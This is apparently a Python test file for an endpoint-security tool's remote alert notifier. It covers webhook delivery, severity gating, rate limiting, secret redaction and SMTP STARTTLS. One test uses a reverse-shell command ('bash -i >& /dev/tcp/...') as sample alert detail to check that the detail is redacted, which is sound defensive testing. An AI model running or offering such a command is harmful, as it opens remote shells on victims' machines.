import json, os, sys, threading, time, unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import remote_alerts as R
from defendra.alerts import Alert


class Sink(BaseHTTPRequestHandler):
    received, status = [], 200
    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        Sink.received.append(json.loads(body))
        self.send_response(Sink.status); self.end_headers()
    def log_message(self, *a): pass


class FakeAlerts:
    def __init__(self): self.emitted = []
    def emit(self, a): self.emitted.append(a)


def make(**over):
    s = {"enabled": True, "min_severity": "HIGH", "webhook_url": "http://127.0.0.1:%d/hook" % PORT,
         "allow_insecure_http": True, "timeout_seconds": 3}
    s.update(over)
    fa = FakeAlerts()
    return R.RemoteNotifier({"remote_alerts": s}, fa), fa


class RemoteAlertTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        global PORT
        cls.srv = HTTPServer(("127.0.0.1", 0), Sink); PORT = cls.srv.server_address[1]
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls): cls.srv.shutdown()

    def setUp(self): Sink.received.clear(); Sink.status = 200

    def wait(self, n=1, t=5):
        end = time.time() + t
        while len(Sink.received) < n and time.time() < end: time.sleep(0.05)

    # --- off by default --------------------------------------------------------------------
    def test_disabled_by_default_sends_nothing(self):
        n = R.RemoteNotifier({}, FakeAlerts()); n.start()
        n.handle(Alert("CRITICAL", "AUTH", "x"))
        self.assertFalse(n.active); self.assertTrue(n.q.empty())

    def test_enabled_without_channel_is_a_reported_problem(self):
        n, _ = make(webhook_url="")
        self.assertFalse(n.active); self.assertTrue(any("no channel" in p for p in n.problems))

    def test_https_required_unless_explicitly_allowed(self):
        self.assertTrue(R.validate({**R.DEFAULT, "enabled": True, "webhook_url": "http://example.com/h"}))
        self.assertFalse(R.validate({**R.DEFAULT, "enabled": True, "webhook_url": "https://example.com/h"}))

    # --- content ------------------------------------------------------------------------------
    def test_end_to_end_webhook_and_detail_hidden_by_default(self):
        n, _ = make(); n.start()
        n.handle(Alert("CRITICAL", "EDR", "Reverse shell", "bash -i >& /dev/tcp/1.2.3.4/9 secret=hunter2", remote_ip="203.0.113.7"))
        self.wait()
        self.assertEqual(len(Sink.received), 1)
        text = Sink.received[0]["text"]
        self.assertIn("[CRITICAL] EDR: Reverse shell", text); self.assertIn("203.0.113.7", text)
        self.assertNotIn("hunter2", text); self.assertNotIn("/dev/tcp", text)
        n.stop()

    def test_detail_included_only_when_opted_in(self):
        n, _ = make(include_detail=True); n.start()
        n.handle(Alert("HIGH", "EDR", "t", "cmd line here")); self.wait()
        self.assertIn("cmd line here", Sink.received[0]["text"]); n.stop()

    # --- gating and limits ---------------------------------------------------------------------
    def test_below_min_severity_not_queued_and_remote_source_ignored(self):
        n, _ = make()
        n.handle(Alert("MEDIUM", "NETWORK", "x")); n.handle(Alert("CRITICAL", "REMOTE", "loop"))
        self.assertTrue(n.q.empty())

    def test_rate_limiter(self):
        rl = R.RateLimiter(3); t = 1000.0
        self.assertEqual([rl.allow(t) for _ in range(5)], [True, True, True, False, False])
        self.assertEqual(rl.take_dropped(), 2)
        self.assertTrue(rl.allow(t + 3601))

    def test_queue_full_never_blocks_the_caller(self):
        n, _ = make(); start = time.time()
        for _ in range(1000): n.handle(Alert("CRITICAL", "AUTH", "flood"))     # worker not started
        self.assertLess(time.time() - start, 1.0); self.assertLessEqual(n.q.qsize(), 200)

    # --- failures ---------------------------------------------------------------------------------
    def test_failed_send_raises_a_low_alert_without_leaking_the_secret(self):
        n, fa = make(webhook_url="", telegram_token="123:SECRETTOKEN", telegram_chat_id="42")
        with mock.patch("urllib.request.urlopen", side_effect=OSError("https://api.telegram.org/bot123:SECRETTOKEN/sendMessage failed")):
            res = n.deliver("s", "t")
        self.assertEqual(res["telegram"], "OSError")
        self.assertEqual(fa.emitted[0].severity, "LOW")
        blob = json.dumps([vars(a) for a in fa.emitted]) + str(n.last_error)
        self.assertNotIn("SECRETTOKEN", blob)

    def test_http_error_reports_status_only(self):
        Sink.status = 500
        n, fa = make()
        res = n.deliver("s", "t")
        self.assertEqual(res["webhook"], "HTTP 500")

    # --- email ---------------------------------------------------------------------------------------
    def test_email_uses_starttls_before_login(self):
        n, _ = make(webhook_url="", smtp_host="mail.example.com", smtp_port=587, smtp_user="u", smtp_password="p",
                    smtp_from="a@example.com", smtp_to="b@example.com")
        with mock.patch("smtplib.SMTP") as smtp:
            n.deliver("subj", "body")
        calls = [c[0] for c in smtp.return_value.method_calls]
        self.assertEqual(calls, ["starttls", "login", "send_message"])
        smtp.assert_called_once_with("mail.example.com", 587, timeout=3)


if __name__ == "__main__":
    unittest.main()
